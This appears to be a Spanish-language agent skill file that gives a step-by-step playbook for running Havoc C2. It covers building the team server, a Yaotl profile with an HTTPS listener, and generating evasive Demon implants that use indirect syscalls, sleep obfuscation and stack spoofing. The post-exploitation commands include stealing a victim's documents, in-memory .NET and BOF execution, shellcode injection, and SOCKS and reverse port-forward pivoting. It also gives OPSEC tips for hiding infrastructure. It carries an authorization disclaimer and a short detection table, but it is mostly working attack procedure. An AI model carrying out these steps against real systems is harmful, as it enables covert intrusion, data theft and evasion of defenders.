---
name: operar-havoc-c2
description: Despliega un team server de Havoc C2 con perfiles maleables Yaotl, genera
  agentes Demon evasivos usando llamadas al sistema indirectas y ofuscación de suspensión,
  y ejecuta operaciones de post-explotación y pivoteo. Úsalo durante ejercicios de
  red team autorizados y sujetos a reglas de enfrentamiento para emulación de adversarios
  que requieran un ciclo de vida C2 completo (configuración del servidor, generación
  de implantes evasivos, asignación de tareas y pivoteo lateral).
domain: cybersecurity
subdomain: red-teaming
tags:
- red-team
- comando-y-control
- havoc
- agente-demon
- emulacion-de-adversarios
- evasion
- post-explotacion
- ofuscacion-de-suspension
nist_csf:
- DE.CM-01
mitre_attack:
- T1071.001
---

# Operación de Havoc C2

> **Aviso legal:** Esta habilidad está destinada únicamente a pruebas de seguridad autorizadas, ejercicios de red team sancionados y educación. Desplegar un marco C2 o sus agentes contra sistemas que no te pertenecen o sin autorización explícita por escrito es ilegal. Opera estrictamente bajo un documento firmado de reglas de enfrentamiento (rules of engagement).

## Descripción general

Havoc es un marco moderno de comando y control de código abierto creado por `@C5pider` (https://github.com/HavocFramework/Havoc). Su implante principal, **Demon**, está escrito en C y ensamblador, y fue diseñado desde cero para la evasión: admite llamadas al sistema indirectas (Hell's Gate / Halo's Gate), suplantación de dirección de retorno y pila (stack spoofing), y técnicas de ofuscación de suspensión (Ekko / FOLIAGE) que cifran el agente en memoria mientras duerme. El **team server** es el backend que inicia listeners, encola tareas, gestiona los registros de agentes e intermedia las conexiones de operadores mediante un WebSocket cifrado. Los operadores se conectan mediante el **cliente** de Havoc, una interfaz gráfica Qt.

El comportamiento de Havoc se controla mediante un **perfil Yaotl** —un lenguaje de configuración derivado de HCL de HashiCorp— que define el team server, los operadores, los listeners y los valores predeterminados de Demon. Dado que Havoc ha sido observado en intrusiones reales y es preferido por sus funciones de evasión, emplearlo durante ejercicios autorizados resulta valioso para emular tácticas avanzadas y probar si el EDR y los sensores de red detectan su C2 sobre HTTP(S) y sus técnicas en memoria. Esta habilidad cubre la compilación de Havoc, la creación de un perfil, el inicio del team server, la generación de agentes Demon, la post-explotación y el movimiento lateral.

## Cuándo utilizarlo

- Cuando un ejercicio autorizado de red team requiera un C2 evasivo con interfaz gráfica
- Al emular un adversario que utiliza Havoc/Demon (según inteligencia de amenazas) en un ejercicio de purple team
- Al validar la detección por parte del EDR de syscalls indirectas, ofuscación de suspensión y stack spoofing
- Al demostrar el impacto de post-explotación y movimiento lateral para un informe

## Requisitos previos

- Un host Linux dedicado (Debian/Ubuntu/Kali) para el team server
- Go 1.18+ para el team server; Python 3.10 y librerías Qt5 para el cliente
- `mingw-w64` y `nasm` para compilación cruzada de Demon hacia objetivos Windows
- Autorización firmada / reglas de enfrentamiento

Instala las dependencias y compila desde el código fuente:

```bash
# Clone the framework
git clone https://github.com/HavocFramework/Havoc.git
cd Havoc

# Debian/Ubuntu/Kali build dependencies
sudo apt update && sudo apt install -y \
  git build-essential cmake libfontconfig1 libglu1-mesa-dev libgtest-dev \
  libspdlog-dev libboost-all-dev libncurses5-dev libgdbm-dev libssl-dev \
  libreadline-dev libffi-dev libsqlite3-dev libbz2-dev qtbase5-dev qtchooser \
  qt5-qmake qtbase5-dev-tools libqt5websockets5 libqt5websockets5-dev \
  qtdeclarative5-dev golang-go python3.10 python3.10-dev mingw-w64 nasm

# Build the team server
make ts-build

# Build the client
make client-build
```

## Objetivos

- Redactar un perfil Yaotl definiendo el team server, los operadores y un listener
- Iniciar el team server de Havoc y conectarse con el cliente
- Crear un listener HTTP(S)
- Generar un agente Demon evasivo (EXE / shellcode) con ofuscación de suspensión
- Interactuar con Demon y ejecutar comandos de post-explotación
- Ejecutar ensamblados .NET y BOF en memoria
- Pivotar a través del punto de apoyo mediante SOCKS y reenvío de puertos

## Mapeo a MITRE ATT&CK

| ID | Técnica | Uso en esta habilidad |
|----|-----------|-------------------|
| T1071.001 | Application Layer Protocol: Web Protocols | El listener HTTP(S) de Demon transporta C2 sobre protocolos web para mezclarse con tráfico normal |

Técnicas relacionadas ejercitadas en el flujo de trabajo:

| ID | Técnica |
|----|-----------|
| T1027.007 | Obfuscated Files or Information: Dynamic API Resolution (syscalls indirectas) |
| T1620 | Reflective Code Loading (.NET / BOF en memoria) |
| T1055 | Process Injection |
| T1090.001 | Internal Proxy (pivote SOCKS) |

## Flujo de trabajo

### Paso 1: Escribir un perfil Yaotl

Crea `profiles/engagement.yaotl` definiendo el team server, un operador y un listener HTTP. Yaotl tiene estilo HCL:

```hcl
Teamserver {
    Host = "0.0.0.0"
    Port = 40056

    Build {
        Compiler64 = "/usr/bin/x86_64-w64-mingw32-gcc"
        Nasm = "/usr/bin/nasm"
    }
}

Operators {
    user "operator1" {
        Password = "ChangeMe_Str0ng!"
    }
}

Listeners {
    Http {
        Name     = "https-listener"
        Hosts    = ["c2.example.com"]
        HostBind = "0.0.0.0"
        PortBind = 443
        PortConn = 443
        Secure   = true   # HTTPS
    }
}

Demon {
    Sleep = 30
    Jitter = 25

    TrustXForwardedFor = false

    Injection {
        Spawn64 = "C:\\Windows\\System32\\notepad.exe"
        Spawn32 = "C:\\Windows\\SysWOW64\\notepad.exe"
    }
}
```

### Paso 2: Iniciar el team server

Ejecuta el team server con tu perfil (los puertos privilegiados pueden requerir `sudo`):

```bash
# Verbose run with a custom profile
./havoc server --profile profiles/engagement.yaotl -v

# Add debug logging
./havoc server --profile profiles/engagement.yaotl --verbose --debug
```

### Paso 3: Conectar con el cliente

Inicia el cliente Qt y conéctate al team server usando las credenciales de operador del perfil:

```bash
./havoc client
```

En el cuadro de diálogo de conexión, introduce el host del team server, el puerto `40056`, el nombre de operador `operator1` y la contraseña del perfil. Una vez conectado aparecerán el panel de Demon y las vistas de listeners.

### Paso 4: Crear o verificar un listener

El listener HTTP definido en el perfil se carga automáticamente. Para agregar otro en tiempo de ejecución usa **Listeners → Add** en la interfaz gráfica y configura: Name, Hosts (dominios/IP de callback), HostBind, PortBind, PortConn y si es Secure (HTTPS).

### Paso 5: Generar un agente Demon

En la interfaz gráfica ve a **Attack → Payload** y configura la compilación de Demon:

- **Listener:** `https-listener`
- **Arquitectura:** `x64`
- **Formato:** `Windows Exe`, `Windows Dll` o `Windows Shellcode`
- **Sleep:** por ejemplo, `30` segundos con jitter
- **Indirect Syscalls:** Habilitado (Hell's Gate / Halo's Gate)
- **Técnica de suspensión (Sleep):** `Ekko` (cifra la memoria del agente durante la espera)
- **Stack Spoofing / Proxy Loading:** Habilitado
- **Sleep Jmp Gadget:** según disponibilidad

Haz clic en **Generate** para producir el payload. Entrégalo al objetivo mediante tu método autorizado de acceso inicial.

### Paso 6: Interactuar con el agente Demon

Cuando un Demon se conecta aparece en la tabla de sesiones. Haz clic derecho → **Interact** (o doble clic) para abrir la consola. Comandos principales de post-explotación:

```
# Situational awareness
whoami
pwd
ls
ps
ipconfig
net localgroup administrators

# Token / privilege
getprivs
token list

# File operations
download C:\Users\victim\Documents\secrets.docx
upload /opt/tools/tool.exe C:\Windows\Temp\tool.exe
```

### Paso 7: Ejecución en memoria (.NET y BOF)

Demon admite la ejecución en memoria de ensamblados .NET y Beacon Object Files, evitando escrituras en disco:

```
# Execute a .NET assembly in-memory (e.g., Seatbelt, Rubeus)
dotnet inline-execute /opt/tools/Seatbelt.exe -group=system

# Run a Beacon Object File
inline-execute /opt/bofs/whoami.o
```

### Paso 8: Inyección y migración de procesos

```
# Inject shellcode into a spawned/target process
shellcode inject x64 PID /tmp/payload.bin

# Run an assembly under a sacrificial process per profile Injection settings
proc create C:\Windows\System32\notepad.exe
```

### Paso 9: Pivotar hacia redes segmentadas

```
# Start a SOCKS5 proxy through the Demon for proxychains tooling
socks add 1080

# Port forward (reverse) to reach an internal service
rportfwd add 8443 10.0.5.20 443
```

### Paso 10: Limpieza

```
# Remove uploaded artifacts and exit the agent cleanly
rm C:\Windows\Temp\tool.exe
exit
```

Detén el team server (`Ctrl-C`) y revoca las credenciales de operador al finalizar el ejercicio.

## Herramientas y recursos

| Recurso | Propósito | Enlace |
|----------|---------|------|
| Havoc Framework | Código fuente y versiones | https://github.com/HavocFramework/Havoc |
| Documentación de Havoc | Documentación oficial (teamserver, perfiles, agente) | https://havocframework.com/docs |
| Perfiles de Havoc | Perfiles Yaotl de ejemplo | https://github.com/HavocFramework/Havoc/tree/main/profiles |
| MITRE ATT&CK T1071.001 | Protocolos web | https://attack.mitre.org/techniques/T1071/001/ |

## Consideraciones de OPSEC y detección

| Función de Demon | Propósito | Oportunidad de detección para el defensor |
|---------------|---------|--------------------------------|
| Syscalls indirectas (Hell's/Halo's Gate) | Evadir hooks de API en modo usuario | ETW del kernel (proveedor Threat-Intelligence), anomalías en la pila de llamadas |
| Ofuscación de suspensión (Ekko) | Cifrar el agente en memoria mientras duerme | Escaneo de memoria entre pausas, artefactos de timer-queue/ROP |
| Stack spoofing | Ocultar el implante en las pilas de llamadas | Inicio de hilo en memoria sin respaldo, heurísticas de tramas falsificadas |
| C2 HTTP(S) | Mezclarse con tráfico web | Periodicidad de beaconing, huella digital JA3/TLS, encabezados maleables |

- Ajusta `Sleep` y `Jitter` altos para reducir la regularidad del beacon.
- Coloca redirectores nginx/Apache delante de los listeners HTTP(S); no expongas nunca la IP del team server.
- Prefiere `dotnet inline-execute` / BOF en memoria antes que lanzar procesos hijos.

## Criterios de validación

- [ ] Team server y cliente de Havoc compilados correctamente desde el código fuente
- [ ] Perfil Yaotl creado con team server, operador y listener HTTP(S)
- [ ] Team server iniciado con el perfil y operador conectado mediante el cliente
- [ ] Listener HTTP(S) activo
- [ ] Agente Demon evasivo generado con ofuscación de suspensión y syscalls indirectas
- [ ] Demon se conecta y ejecuta comandos de post-explotación
- [ ] Un ensamblado .NET o BOF se ejecutó en memoria
- [ ] Proxy SOCKS o reenvío de puertos establecido para pivoteo
- [ ] Artefactos eliminados, agente cerrado y team server detenido en la limpieza
